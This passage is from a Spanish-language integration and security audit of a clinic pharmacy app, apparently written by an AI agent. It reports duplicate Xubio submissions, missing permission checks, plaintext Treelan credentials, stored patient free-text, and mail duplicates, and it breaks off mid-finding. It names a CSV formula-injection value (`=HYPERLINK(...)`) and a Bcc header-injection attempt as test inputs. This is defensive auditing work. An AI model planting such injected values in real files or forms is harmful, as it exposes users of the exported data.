# Auditoría de integraciones y facturación — segunda auditoría (Agente 10)

Fecha: 2026-12-14 · Repo: `/home/user/farmacia-quirofano` (rama `claude/auditoria-2`) · Entorno aislado: app en el puerto 4110, bases `a2_int` y `a2_int_r`, servicios externos **simulados** en `127.0.0.1` (Xubio, Treelan, correo e IA). Solo datos sintéticos. No se llamó a ningún sistema real.

## Resumen para directores

- Desde la auditoría anterior la app ganó dos conexiones nuevas: el botón **"Enviar a Xubio"** (facturas de compra al sistema de los contadores) y la **lectura automática de la agenda de Treelan**. Las dos funcionan en el caso normal. Las dos tienen fallas en los casos difíciles.
- **Xubio puede recibir la misma factura dos veces.** Lo reproduje de cuatro maneras: dos toques casi simultáneos, un error de Xubio después de haber creado el comprobante, un corte por tiempo (45 segundos) y anulando el registro de envío. La app no pregunta a Xubio "¿ya la tenés?" antes de reintentar.
- **Cualquier usuario puede enviar a Xubio**, incluso el perfil de "solo lectura" y las circulantes. El nombre de quién la envió lo escribe el celular y se puede falsear. El historial de ese envío queda sin usuario ni dirección de red.
- **Una factura en dólares se manda a Xubio como si fuera en pesos** (cotización 1, sin indicar la moneda). Las notas de crédito sí salen con el tipo correcto (3) y montos positivos.
- **Treelan: el usuario y la clave viajan sin cifrar por Internet** (la dirección por defecto empieza con `http://`, no `https://`). Además, el texto libre de la agenda se guarda tal cual: si alguien escribe el nombre de un paciente en el casillero de la cirugía, queda copiado en la base de la app.
- **Mail de liquidaciones:** ahora exige permiso y deja registro (bien). Pero un doble toque manda dos mails, un corte de red deja un mail enviado sin registro, y **la pantalla puede mostrar un mail y el servidor mandar a otro** cuando el médico tiene dos nombres unidos.
- **Importar Excel de caja sigue duplicando** entre dos celulares y **sigue descartando en silencio** un gasto repetido legítimo. Además, si se vuelve a importar la planilla que la propia app exporta, los movimientos con centavos o en dólares entran de nuevo, deformados.
- Los archivos CSV que la app exporta **no neutralizan fórmulas**: un proveedor llamado `=HYPERLINK(...)` sale tal cual hacia Excel.
- Se corrigieron bien cuatro problemas de la vez anterior: el hueco de sincronización, la cola que arrastraba registros buenos, el reemplazo completo de registros y la copia local.
- **Facturación electrónica (ARCA): todavía no hay base suficiente.** El "cierre" nuevo guarda solo un total por médico identificado por nombre; no alcanza como base de una factura. Más abajo propongo el diseño y el orden.
- **Nota propuesta: 2,2 sobre 5.** 21 hallazgos: 0 críticos (P0), 8 altos (P1), 12 medios (P2), 1 bajo (P3).

## Alcance, método y cobertura real

**Qué ejecuté** (scripts en `AUDITORIA/scripts/integraciones/`, salidas en `AUDITORIA/evidencias/integraciones/`):

| Tema | Cómo se probó | Script → evidencia |
|---|---|---|
| Xubio | Servidor simulado propio (token, proveedor, comprobante de compra) con modos de falla. La app se apunta ahí con la variable `XUBIO_URL`, que el código ya admite. | `simulados.js`, `xubio1.js`, `xubio2.js`, `modo2.js` → `xubio1.txt`, `xubio2.txt`, `modo2.txt` |
| Treelan | Treelan simulado (entrada + agenda diaria en HTML) con un paciente sintético metido en la grilla. | `treelan1.js`, `treelan2.js` → `treelan1.txt`, `treelan2.txt` |
| Mail | Servidor de correo simulado con cifrado (certificado propio). | `mail1.js` → `mail1.txt` |
| Lectura con IA | API de IA simulada (la librería admite `ANTHROPIC_BASE_URL`). | `ia1.js` → `ia1.txt` |
| QR de ARCA | La función `qrAfip` extraída de `app.html` y corrida con 12 QR sintéticos. | `qr2.js` → `qr2.txt` |
| Importar / exportar | Navegador real (Playwright): dos celulares, ida y vuelta del CSV, fórmulas. | `imp2.js` → `imp2.txt`, `caja-2026-11.csv` |
| API propia | Contrato, idempotencia, versión, 300 escrituras con 3 lectores. | `api2.js`, `lote2.js` → `api2.txt`, `lote2.txt` |
| Portal del médico | Sesión de médico por API. | `portal2.js` → `portal2.txt` |

Probé en los dos modos: clave común encendida (base `a2_int`) y usuarios personales con la clave común apagada y `VALIDACION=rechazar` (base `a2_int_r`).

**Qué NO se pudo auditar:**
- **Xubio real.** No sé si Xubio rechaza un segundo comprobante con el mismo `externalId` o el mismo número. Mi simulado no lo rechaza. Si Xubio real lo rechazara, el daño de INT2-01 sería menor; hay que probarlo en la cuenta de prueba de Xubio. Tampoco pude confirmar que los códigos de tipo 6 ("Recibo") y 99 ("Otro"), ni el signo de la nota de crédito, sean los que Xubio espera.
- **Treelan real.** No vi la página verdadera: no puedo afirmar si el casillero de cirugía trae nombres de pacientes. Sí comprobé que lo que venga en ese casillero se guarda sin filtrar.
- **Correo real** (Gmail) y **IA real**: solo simulados. El costo por factura es una estimación, no una medición.
- **Excel:** verifiqué el contenido de los CSV, no los abrí en Excel. La ejecución de una fórmula depende de la versión y de los avisos de Excel.
- Importación de la planilla de sueldos del estudio, historial de médicos (JSON) e importación JSON de Dirección: solo lectura de código.
- Producción: no se accedió. No sé qué variables están cargadas en Render (por ejemplo, si `TREELAN_URL` está redefinida con `https`).

## Estado de los hallazgos de la auditoría anterior

| ID anterior | Estado | Evidencia en una línea |
|---|---|---|
| INT-01 hueco de sincronización | **CORREGIDO** | 300 escrituras en paralelo con 3 lectores sondeando: `perdidos por lector: [0,0,0]` (`api2.txt`). Candado `pg_advisory_xact_lock` en `server.js:444`. |
| INT-02 importar desde dos celulares duplica | **SIGUE** | `egr Bar Prueba Dos 7000 ×2`, `mcobro Dr. Prueba Inexistente Dos 30000 ×2` (`imp2.txt`). Ver INT2-13. |
| INT-03 descarta filas iguales en silencio | **SIGUE** | Vista previa con 4 filas sin marcar → "Se cargaron 3 movimiento(s)" (`imp2.txt`). Ver INT2-14. |
| INT-04 un rechazado arrastra a los buenos | **CORREGIDO** | Cola con un inválido en el medio: en la base quedan `lote_ok_1..3`; apartado solo el inválido, y queda en el historial (`lote2.txt`). |
| INT-05 API sin contrato | **PARCIAL** | Existe `validar.js`, pero por defecto solo anota. En modo rechazar frena la factura con total en texto (400) y deja pasar el pago a una factura inexistente (200) (`api2.txt`, `modo2.txt`). Ver INT2-17. |
| INT-06 factura duplicada y pagos sin tope | **PARCIAL** | La pantalla ahora pide confirmar. El servidor acepta dos facturas iguales: `{"done":["1","2"]} → en la base: 2` (`api2.txt`). |
| INT-07 proveedores y médicos por texto | **PARCIAL** | Hay padrón de proveedores con CUIT (`t:"prov"`) y CUIT en la ficha del médico. Los médicos siguen identificados por nombre y el padrón admite dos proveedores con el mismo CUIT (`api2.txt`). Ver INT2-18. |
| INT-08 facturación y Xubio inexistentes | **PARCIAL** | Existe el envío de compras a Xubio. Facturación electrónica de ventas: sigue sin existir. Ver INT2-20. |
| INT-09 reemplazo completo deshace una anulación | **CORREGIDO** | `set distinto: 409`, `quitar anulación: 409` (`api2.txt`). Queda un resto: se puede cambiar el total de una factura anulada o ya enviada (INT2-04). |
| INT-10 mail sin registro ni idempotencia | **PARCIAL** | Hay permiso y registro en el servidor con huella del PDF. Siguen los duplicados, el envío sin registro y el PDF armado por el navegador (`mail1.txt`). Ver INT2-08 a INT2-10. |
| INT-11 lectura con IA sin registro ni aviso | **SIGUE** | `¿quedó registro en la base de la lectura? 0`; cualquier perfil puede leer; mismos reintentos (`ia1.txt`). Ver INT2-11. |
| INT-12 QR sin validar | **SIGUE** | CUIT con dígito malo, receptor ajeno, dominio falso, sin CAE, importe negativo: todos aceptados (`qr2.txt`). Ver INT2-12. |
| INT-13 registro de eventos insuficiente | **PARCIAL** | El historial ya guarda usuario, IP y valor anterior (`api2.txt`). El registro de Xubio queda sin usuario ni IP; fallos de mail e IA no se guardan. |
| INT-14 copia local sin límite | **CORREGIDO (por inspección)** | La copia pasó a IndexedDB (`shim.js:13-60`). La cola de pendientes sigue en `localStorage`. No lo probé con volumen; lo verifica el agente de datos. |
| INT-15 Treelan a mano e importación JSON sin esquema | **PARCIAL** | Treelan ahora se lee solo (120 días por lectura). La importación JSON de Dirección sigue sin esquema (`app.html:2925`). Aparecen riesgos nuevos: INT2-06 e INT2-07. |

Resumen: 4 corregidos, 7 parciales, 4 siguen.

## Hallazgos actuales

Resumen: P0: 0 · P1: 8 · P2: 12 · P3: 1 · Total: 21.

### INT2-01 — Xubio puede recibir dos veces la misma factura de compra

| Campo | Valor |
|---|---|
| Identificador | INT2-01 |
| Agente | Integraciones (10) |
| Módulo | Xubio (`POST /api/xubio/factura`, `xubio.js`) |
| Tipo | Error comprobado (contra Xubio simulado) |
| Gravedad | P1 alto |
| Probabilidad | Media. Xubio lento o caído es habitual; el doble toque desde dos pantallas también. |
| Descripción | La app controla "ya enviada" mirando si existe un registro `t:"xubio"` **antes** de llamar a Xubio, y lo graba **después**. No hay candado, ni estado "enviando", ni consulta a Xubio antes de reintentar. Cuatro caminos duplican: (a) dos pedidos al mismo tiempo; (b) Xubio crea el comprobante y contesta error 500; (c) Xubio crea y no contesta: la app corta a los 45 s; (d) alguien anula el registro de envío y vuelve a mandar. En (a) quedan además dos registros `xubio` vivos. La app sí manda `externalId: "fq-<id>"`, pero nunca lo usa para preguntar. |
| Evidencia concreta | `xubio1.txt` X3: `A 200 {"tx":1002} B 200 {"tx":1003}` → `comprobantes en Xubio con externalId fq-…: 2`, `registros t:xubio vivos: 2`. X4: `1er intento 422 "Xubio respondió: error 500"`, `registro t:xubio: 0`, `reintento 200`, `comprobantes en Xubio con ese externalId: 2`. `xubio2.txt` X5: `502 "No se pudo conectar con Xubio. Probá de nuevo en un rato." tardó 45 s` → reintento 200 → `comprobantes en Xubio de esa factura: 2`. X13b: anular el registro (200) → `reenvío: 200` → 2 comprobantes. |
| Archivo y ubicación | `server.js:574-594` (control en 581-582, envío en 584, registro en 586-592); `xubio.js:44-56` y `119-126` |
| Pasos para reproducir | `node AUDITORIA/scripts/integraciones/simulados.js &`, `levantar.sh a2_int`, `node xubio1.js` y `node xubio2.js`. |
| Resultado esperado | Un comprobante por factura, pase lo que pase con la red. |
| Resultado observado | Dos comprobantes iguales en el sistema contable. El mensaje al usuario invita a reintentar ("Probá de nuevo en un rato"). |
| Impacto operativo | Los contadores encuentran compras duplicadas y deben anularlas a mano en Xubio. Nadie en la clínica se entera: la app muestra "Enviada" una sola vez. |
| Impacto económico | Crédito fiscal de IVA y deuda con el proveedor duplicados en la contabilidad. Ejemplo sintético: una factura de $ 7.958.407,10 duplicada suma $ 1.381.208,49 de IVA de más. Riesgo de pago doble si los contadores pagan desde Xubio. **Salvedad:** no probé si Xubio real rechaza el duplicado. |
| Solución propuesta | 1) Reservar antes de enviar: grabar el registro `xubio` con estado `enviando` e id fijo `xb-<id de factura>` usando "crear si no existe"; el segundo pedido recibe 409. 2) Ante error 5xx o corte por tiempo, dejar el estado `incierto` y **consultar a Xubio** (por `externalId` o por proveedor + número) antes de permitir el reintento. 3) El registro de envío no se anula desde la app; se "revierte" con un paso propio que primero verifica en Xubio. 4) Confirmar con Xubio si `externalId` es único. |
| Complejidad (horas) | 8-12 |
| Verificación de la corrección | Repetir `xubio1.js` y `xubio2.js`: en X3, X4, X5 y X13b debe quedar 1 comprobante. Agregar la prueba a `pruebas/api/`. |
| Estado vs auditoría anterior | Nuevo (PR 46) |

### INT2-02 — Cualquier usuario envía a Xubio, incluso "solo lectura"; el autor se puede falsear y el historial queda sin firma

| Campo | Valor |
|---|---|
| Identificador | INT2-02 |
| Agente | Integraciones (10) |
| Módulo | Xubio, permisos |
| Tipo | Vulnerabilidad confirmada |
| Gravedad | P1 alto |
| Probabilidad | Media |
| Descripción | El servidor no revisa el perfil en `/api/xubio/factura`. El botón solo se oculta en pantalla (`can("admin")`). El campo `por` (quién envió) llega desde el navegador y se guarda sin comparar con la sesión. El registro `xubio` se inserta directo en la base, sin pasar por permisos ni validación, y su renglón de historial queda sin usuario ni IP. Además, Jefa y Administración pueden escribir a mano un registro `t:"xubio"` que marca una factura como "enviada" sin haberla enviado. El límite de 60 envíos cada 15 minutos es por IP: toda la clínica comparte una. |
| Evidencia concreta | `modo2.txt` (clave común **apagada**): `jefa → 200 enviada`, `circ → 200`, `circ2 → 200`, `adm → 200`, `dir → 200`, `dirv → 200`; `comprobantes creados en Xubio: 6`; `historial de los registros xubio: [{"usuario":null,"ip":null}]`. `xubio2.txt`: todos los registros quedaron `por: Juan` aunque los enviaron otros usuarios. `xubio1.txt` X15: registro falso escrito → `envío real: 409 "Esta factura ya se mandó a Xubio"`. |
| Archivo y ubicación | `server.js:574-594` (sin `PERMS.can`; `por` del cuerpo en 576; historial sin usuario en 592); `permisos.js:26`; `app.html:864` |
| Pasos para reproducir | `levantar.sh a2_int_r VALIDACION=rechazar` y `node modo2.js`. |
| Resultado esperado | Solo Administración y Dirección envían. El autor es el usuario de la sesión. El perfil "solo lectura" no provoca ninguna escritura, ni adentro ni afuera. |
| Resultado observado | Los seis perfiles envían. El autor es el texto que mande el navegador. |
| Impacto operativo | Un perfil de solo lectura (que sí ve las facturas) puede cargar comprobantes en la contabilidad. No se puede reconstruir quién envió qué. |
| Impacto económico | Indirecto: asientos contables sin responsable; facturas marcadas "enviadas" que nunca llegaron (compras sin registrar ante los contadores). |
| Solución propuesta | Exigir `PERMS.can(yo.rol,"admin")` (y negar a `dirv`); tomar `por` de `yo.nombre`; escribir el registro por el mismo camino que el resto (permisos + historial con usuario e IP); sacar `xubio` de los tipos que se pueden escribir por `/api/write`; límite por usuario. |
| Complejidad (horas) | 3-4 |
| Verificación de la corrección | `modo2.js`: circ, circ2, jefa (según se decida) y dirv → 403; historial con usuario e IP; alta manual de `t:"xubio"` → 403. |
| Estado vs auditoría anterior | Nuevo |

### INT2-03 — Una factura en dólares se manda a Xubio como factura en pesos

| Campo | Valor |
|---|---|
| Identificador | INT2-03 |
| Agente | Integraciones (10) |
| Módulo | Xubio, facturas en dólares |
| Tipo | Error comprobado |
| Gravedad | P2 medio |
| Probabilidad | Alta para toda factura en dólares que se envíe |
| Descripción | La app guarda la factura en dólares convertida a pesos (total y cada impuesto multiplicados por la cotización) y conserva `usd` y `tc`. Al enviar, `xubio.js` manda `cotizacion: 1` fijo, no manda moneda y no usa `usd` ni `tc`. Xubio recibe una factura en pesos. Además cada renglón se redondea por separado: la suma de renglones puede diferir del total en 1 centavo. |
| Evidencia concreta | `xubio1.txt` X11: `enviado: cotizacion 1 moneda undefined importeMonPrincipal 1455980.32 … ¿algún campo dice dólares? false`. `xubio2.txt` X11b: `importeMonPrincipal 7958407.1 suma de renglones 7958407.11`. |
| Archivo y ubicación | `xubio.js:113` (`cotizacion: 1`); `app.html:2043-2044` (conversión y redondeo por renglón) |
| Pasos para reproducir | `node xubio1.js` (X11) y `node xubio2.js` (X11b). |
| Resultado esperado | El comprobante en la moneda original con su cotización (o, si los contadores prefieren pesos, una leyenda con el monto en dólares y la cotización), y renglones que sumen exactamente el total. |
| Resultado observado | Pesos, cotización 1, sin rastro del dólar; diferencia de 1 centavo posible. |
| Impacto operativo | La deuda en dólares con el proveedor queda en pesos históricos en la contabilidad. Al pagar con otra cotización, la diferencia de cambio no se puede calcular desde Xubio. Un descuadre de 1 centavo puede hacer que Xubio rechace el comprobante. |
| Impacto económico | Medio: deuda en moneda extranjera subvaluada en los libros con inflación y devaluación. |
| Solución propuesta | Definir con los contadores cómo quieren las compras en dólares. Si es en moneda original: enviar moneda, `cotizacion: f.tc` e importes en dólares (guardar también el detalle en dólares en `imp`). Ajustar el último renglón para que la suma coincida con el total. Mientras tanto: bloquear el envío de facturas con `usd > 0` con un mensaje claro. |
| Complejidad (horas) | 4-6 (más la definición contable) |
| Verificación de la corrección | X11: el comprobante lleva moneda y cotización reales; X11b: suma de renglones = total. |
| Estado vs auditoría anterior | Nuevo |

### INT2-04 — Lo que cambia después de enviar no llega a Xubio y nadie lo concilia

| Campo | Valor |
|---|---|
| Identificador | INT2-04 |
| Agente | Integraciones (10) |
| Módulo | Xubio, facturas |
| Tipo | Error comprobado |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | Una factura ya enviada se puede anular o modificar (total, impuestos) en la app. No sale ningún aviso a Xubio, no cambia el cartel "Enviada a Xubio" y no existe una lista de diferencias. Tampoco se puede reenviar: la app contesta "ya se mandó". |
| Evidencia concreta | `xubio1.txt` X13: `anular factura: 200`, `pedidos nuevos a Xubio tras anular: 0 · registro xubio sigue vivo`. `modo2.txt`: `cambiar total e impuestos: 200 · pedidos nuevos a Xubio: 0 · reenvío: "Esta factura ya se mandó a Xubio"`. `api2.txt`: `cambiar el total de una factura anulada: 200 → 999999`. |
| Archivo y ubicación | `server.js:472-484` (los cambios no miran si hay envío); `server.js:579-582`; `app.html:861-865` |
| Pasos para reproducir | `node xubio1.js` (X13), `node modo2.js` (último bloque). |
| Resultado esperado | Una factura enviada queda bloqueada para cambios de importes; anularla exige avisar ("anulá también en Xubio") y deja una tarea pendiente visible. |
| Resultado observado | App y Xubio quedan distintos sin aviso. |
| Impacto operativo | La contabilidad conserva compras que la clínica anuló, o con otro importe. |
| Impacto económico | Medio: crédito fiscal y deuda de facturas anuladas siguen en los libros. |
| Solución propuesta | Guardar en el registro `xubio` una huella de lo enviado (total, impuestos, número). Bloquear en el servidor los cambios de `total`, `imp`, `nro`, `prov` y `fecha` si existe envío vivo. Al anular una factura enviada, crear una tarea "anular en Xubio" (o hacerlo por API si los contadores lo aprueban). Pantalla "Diferencias con Xubio". |
| Complejidad (horas) | 6-8 |
| Verificación de la corrección | Cambiar el total de una factura enviada → 409; anularla → aparece la tarea pendiente. |
| Estado vs auditoría anterior | Nuevo |

### INT2-05 — Xubio: se envía sin validar los datos fiscales y con supuestos fijos

| Campo | Valor |
|---|---|
| Identificador | INT2-05 |
| Agente | Integraciones (10) |
| Módulo | Xubio (`xubio.js`) |
| Tipo | Error comprobado (los primeros tres) y riesgo potencial (el resto) |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | (a) El CUIT solo se controla por cantidad de dígitos: uno con dígito verificador inválido crea un proveedor nuevo en Xubio. (b) No se controla que netos + IVA + percepciones sumen el total: el control está solo en la pantalla. (c) Si Xubio contesta 200 sin datos, se registra como enviada con número de Xubio vacío. (d) El proveedor nuevo se crea como "Responsable Inscripto" salvo letra C; un exento o un monotributista con factura B queda mal categorizado. (e) Si en Xubio hay dos fichas con el mismo CUIT, se usa la primera sin avisar. (f) Para buscar el proveedor se baja la lista completa en cada envío; no vi paginación. (g) Las percepciones de Ingresos Brutos van todas a un solo código, sin jurisdicción. (h) Las facturas B y C sin IVA discriminado no se pueden enviar salvo cargándolas como "exento". (i) "Recibo" sale como tipo 6 y "Otro" como 99: no pude confirmar que Xubio use esos códigos. (j) Todos los renglones dicen "Insumos de farmacia de quirófano", provincia CABA y condición de pago 1. (k) Las variables `XUBIO_*` no están en `render.yaml` ni en el `README`. |
| Evidencia concreta | `xubio1.txt` X8c: CUIT `30-11111111-1` (dígito inválido) → `200 … "proveedorNuevo":true`. X23: `importeMonPrincipal 999 renglón 121000`. X19: `200 {"ok":true,"tx":null}`. X8: `proveedor usado: {"id":501}` habiendo dos. `modo2.txt`: `factura B/C sin IVA discriminado → 422 "Le falta: detalle de netos e IVA"`; `xubio2.txt`: `Recibo → 200 tipo enviado 6`, `Otro → 200 tipo enviado 99`. |
| Archivo y ubicación | `xubio.js:25` (tipos), `60-73` (faltantes), `75-92` (proveedor), `94-117` (comprobante) |
| Pasos para reproducir | `node xubio1.js`, `node xubio2.js`, `node modo2.js`. |
| Resultado esperado | El servidor rechaza antes de enviar: CUIT inválido, sumas que no cierran, fecha inválida. Respuesta sin identificador = "incierto", no "enviada". Condición frente al IVA tomada del padrón. |
| Resultado observado | Se envía y se registra. |
| Impacto operativo | Proveedores basura en Xubio; comprobantes que los contadores deben corregir. |
| Impacto económico | Bajo a medio: horas de los contadores; percepciones mal imputadas por jurisdicción. |
| Solución propuesta | Validar en `faltantes()`: dígito verificador, suma con tolerancia de 1 centavo, fecha real, tipo permitido (bloquear "Recibo" y "Otro" hasta confirmar códigos). Agregar condición frente al IVA y jurisdicción de percepción al padrón de proveedores y guardar ahí el id de Xubio. Documentar las variables en `README` y `render.yaml`. |
| Complejidad (horas) | 6-10 |
| Verificación de la corrección | X8c y X23 → 422; X19 → estado incierto. |
| Estado vs auditoría anterior | Nuevo |

### INT2-06 — Treelan: usuario y clave viajan sin cifrar por Internet

| Campo | Valor |
|---|---|
| Identificador | INT2-06 |
| Agente | Integraciones (10) |
| Módulo | Treelan (`treelan.js`) |
| Tipo | Vulnerabilidad confirmada (por código y simulación; no se observó el tráfico real) |
| Gravedad | P1 alto |
| Probabilidad | Media: ocurre en cada lectura (al menos una por día). Aprovecharlo exige estar en el camino de la red. |
| Descripción | La dirección por defecto de Treelan empieza con `http://` y apunta a un nombre dinámico de la clínica. El servidor de la app (alojado en Estados Unidos) entra todos los días con un usuario y una clave de Treelan, que es el sistema de historias clínicas. Sin cifrado, usuario, clave, cookie de sesión y las 120 páginas de agenda viajan en texto legible. `render.yaml` no define `TREELAN_URL`, así que rige el valor por defecto salvo que se haya cargado a mano. Además la app sigue cualquier redirección que Treelan indique y le reenvía la cookie. |
| Evidencia concreta | `treelan2.txt`: `URL por defecto: http://<servidor de la clínica>/treelan/`. `treelan1.txt`: el simulado recibió `POST /treelan/logme.php [TLuser=usrprueba&TLpass=<oculta>…]` en texto plano, seguido de 120 pedidos de agenda. |
| Archivo y ubicación | `treelan.js:9` (dirección), `37-48` (entrada), `17-34` (pedidos) |
| Pasos para reproducir | Leer `treelan.js:9`; `node treelan1.js` muestra el pedido de entrada tal como sale. |
| Resultado esperado | Conexión cifrada (`https`) o un túnel privado; usuario de Treelan de solo agenda, sin acceso a historias clínicas. |
| Resultado observado | Texto plano por defecto. No pude verificar qué permisos tiene ese usuario en Treelan. |
| Impacto operativo | Quien capture esa clave entra a Treelan con ese usuario. Si el usuario ve historias clínicas, es una fuga de datos de salud (Ley 25.326, datos sensibles; Ley 26.529, confidencialidad de la historia clínica). |
| Impacto económico | Potencialmente alto (sanciones y daño reputacional); no cuantificable acá. |
| Solución propuesta | 1) Publicar Treelan con `https` (certificado gratuito) o detrás de una VPN o túnel; 2) negarse a arrancar la lectura si la dirección no es `https` (salvo `127.0.0.1`); 3) crear en Treelan un usuario que vea solo la agenda de turnos y cambiar la clave actual; 4) no seguir redirecciones a otro servidor. |
| Complejidad (horas) | 2 en la app; la parte de red depende del proveedor de Treelan |
| Verificación de la corrección | Con `TREELAN_URL=http://…` externo la lectura falla con un mensaje claro; con `https` funciona. |
| Estado vs auditoría anterior | Nuevo (PR posterior a la auditoría) |

### INT2-07 — Treelan: se guarda el texto libre de la agenda, fuera del backup, y un cambio de formato borra días en silencio

| Campo | Valor |
|---|---|
| Identificador | INT2-07 |
| Agente | Integraciones (10) |
| Módulo | Treelan |
| Tipo | Riesgo potencial (datos personales) y error comprobado (lectura vacía) |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | El comentario del código dice "No trae datos de pacientes". El lector toma tres casilleros (cirujano, cirugía, anestesia) y los guarda **sin filtrar** en la tabla `treelan_dia`, por tiempo indefinido. Si en el casillero de cirugía alguien escribe un nombre, un número de historia o una alergia, queda copiado. La pantalla de Dirección solo recibe cantidades (bien). La tabla no entra en la copia de seguridad `/api/backup`. Por otro lado, si Treelan cambia el nombre de una clase de la página, el lector devuelve una lista vacía, **pisa** el día con vacío y registra la lectura como correcta. Los grupos (oftalmología, plástica, Devoto) dependen de una lista fija de apellidos: un cirujano nuevo cae en "plástica". Lo bueno: es solo lectura, pide Dirección, evita dos lecturas a la vez, registra cada intento y, si falla a mitad, conserva los días viejos. |
| Evidencia concreta | `treelan1.txt`: `lo guardado de un día: {"cj":"DR PRUEBA A","cx":"FACO OD - PACIENTE PRUEBA UNO (HC 990001) alergica a penicilina"…}`; `¿el resumen expone el texto? false`; `¿la copia de seguridad incluye la agenda? false`; T4: `días con lectura nueva 10, vieja 110`; T5: dos pedidos a la vez → 124 pedidos (una sola lectura). `treelan2.txt`: clase cambiada → `[]` "el día se guardaría VACÍO y la lectura figura como correcta"; cirujano nuevo → `pl`. |
| Archivo y ubicación | `treelan.js:51-64` (lector), `66-73` (grupos fijos), `105-110` (guarda sin controlar vacío) |
| Pasos para reproducir | `node treelan1.js`, `node treelan2.js`. |
| Resultado esperado | Guardar solo lo necesario para contar (quirófano, hora, cirujano, grupo, color). Alarma si un día hábil que tenía turnos pasa a cero. Plazo de borrado definido. |
| Resultado observado | Texto libre guardado; vacío silencioso. |
| Impacto operativo | El tablero de Dirección puede mostrar cero cirugías agendadas por un cambio de Treelan y parecer correcto. |
| Impacto económico | Decisiones de Dirección sobre proyecciones equivocadas; riesgo legal si hay datos de pacientes copiados en un servidor del exterior sin estar declarado. |
| Solución propuesta | Guardar el grupo ya calculado y un texto recortado sin nombres (o solo el grupo); no pisar un día con turnos por una lectura vacía y marcar la lectura como "dudosa"; lista de cirujanos por grupo configurable desde Dirección; borrar días con más de 13 meses; revisar con quien corresponda la registración de la base y la transferencia internacional (el servidor está en Virginia). |
| Complejidad (horas) | 5-8 |
| Verificación de la corrección | `treelan1.js`: lo guardado ya no contiene "PACIENTE PRUEBA"; `treelan2.js`: página sin filas → lectura fallida, día conservado. |
| Estado vs auditoría anterior | Nuevo (reemplaza a INT-15) |

### INT2-08 — Mail de liquidación: duplicados, envíos sin registro y fallos que no quedan anotados

| Campo | Valor |
|---|---|
| Identificador | INT2-08 |
| Agente | Integraciones (10) |
| Módulo | Mail (`/api/mail/liq`) |
| Tipo | Error comprobado (correo simulado) |
| Gravedad | P2 medio |
| Probabilidad | Media |
| Descripción | No hay clave de "no repetir": el mismo médico, período y PDF se pueden mandar varias veces seguidas. Si el servidor de correo acepta el mensaje pero la confirmación no llega en 25 segundos, la app contesta "no se pudo enviar", no deja registro y el usuario reenvía: el médico recibe dos. Los intentos fallidos (casilla inexistente, clave de correo mal) solo van a la consola de Render, que se pierde. El registro visible en la app (`t:"mmail"`) lo sigue creando el navegador después de la respuesta. No hay reintento automático. Lo bueno: ahora exige permiso, registra en el servidor cada envío con huella del PDF, usuario e IP, y los textos no permiten colar destinatarios. |
| Evidencia concreta | `mail1.txt` M2: `mails al mismo médico, mismo período y mismo PDF: 3 · registros con la misma huella: [3]`. M3: `502 {"error":"envio"} tardó 25 s · mails aceptados por el SMTP en ese intento: 1`; en esa corrida el correo simulado aceptó 4 mensajes y el servidor anotó 3. M4: `casilla: 502`, `clave: 502`, `registro de los intentos fallidos: 0`. M6: intento de agregar `Bcc` → un solo destinatario. |
| Archivo y ubicación | `server.js:530-552`; `server.js:189-218` (envío, 25 s); `app.html:1938-1944` |
| Pasos para reproducir | `node mail1.js`. |
| Resultado esperado | Un mail por médico, período y PDF, salvo "reenviar" explícito. Todo intento queda anotado con su resultado. |
| Resultado observado | Duplicados y huecos en el registro. |
| Impacto operativo | Médicos con liquidaciones repetidas; discusiones de "no me llegó" sin poder demostrar nada. |
| Impacto económico | Bajo directo; reputacional. |
| Solución propuesta | Anotar el intento **antes** de enviar (estado `enviando`) con clave `mail:<médico>:<período>:<huella>`; si ya existe uno enviado, pedir confirmación de reenvío; al terminar, pasar a `enviado`, `fallido` o `incierto`; que el servidor cree también el `mmail`. Es el mismo mecanismo de "bandeja de salida" que hace falta para Xubio y para ARCA. |
| Complejidad (horas) | 6-8 |
| Verificación de la corrección | `mail1.js`: M2 → 1 mail; M3 → queda un registro `incierto`; M4 → 2 registros `fallido`. |
| Estado vs auditoría anterior | Sigue (INT-10, parcial) |

### INT2-09 — El mail puede salir a una casilla distinta de la que muestra la pantalla

| Campo | Valor |
|---|---|
| Identificador | INT2-09 |
| Agente | Integraciones (10) |
| Módulo | Mail, ficha del médico, nombres unidos |
| Tipo | Error comprobado |
| Gravedad | P2 medio |
| Probabilidad | Media en médicos con nombres unidos (hay varios); baja en el resto |
| Descripción | La pantalla elige el mail mirando todos los nombres unidos del médico y toma el más nuevo. El servidor busca solo por el nombre exacto que recibe. Si el mail nuevo quedó cargado bajo el otro nombre, el botón dice "Enviar por mail a nuevo@…" y el servidor manda al viejo. Además el servidor ordena por la fecha que escribió el celular: un renglón con fecha futura gana para siempre. El PDF lleva nombres de pacientes y montos. |
| Evidencia concreta | `mail1.txt` M5: ficha `viejo@` bajo "Dr. Prueba B" y `nuevo@` bajo el nombre unido → `servidor mandó a: 200 {"to":"viejo@prueba.invalid"}`. M5b: renglón con fecha 2099 → `servidor mandó a: {"to":"futuro@prueba.invalid"}` aunque Administración cargó después `correcto@`. |
| Archivo y ubicación | `server.js:537` (búsqueda por nombre exacto y orden por `data->>'ts'`); `app.html:1356` (`fichaDe` usa `canon`), `1336` |
| Pasos para reproducir | `node mail1.js` (M5 y M5b). |
| Resultado esperado | El servidor resuelve los nombres unidos igual que la pantalla y ordena por orden de guardado del servidor. Antes de enviar, confirma "se envía a X". |
| Resultado observado | Destinatario distinto del mostrado. El aviso posterior ("Enviado a …") sí dice la casilla real. |
| Impacto operativo | Una liquidación con nombres de pacientes puede ir a una casilla vieja (por ejemplo, de una secretaria que ya no trabaja con el médico). |
| Impacto económico | Bajo; riesgo de confidencialidad (Ley 25.326 y 26.529). |
| Solución propuesta | En el servidor: resolver alias como en `/m/api/docs` (`server.js:757-759`) y ordenar por `seq`. Que el navegador mande la casilla que mostró y el servidor rechace si no coincide. |
| Complejidad (horas) | 2-3 |
| Verificación de la corrección | M5 → `nuevo@`; M5b → `correcto@`. |
| Estado vs auditoría anterior | Nuevo |

### INT2-10 — La liquidación que se envía la arma el navegador y no queda atada al cierre

| Campo | Valor |
|---|---|
| Identificador | INT2-10 |
| Agente | Integraciones (10) |
| Módulo | Mail, liquidación, cierre |
| Tipo | Riesgo potencial (parte comprobada) |
| Gravedad | P2 medio |
| Probabilidad | Media |
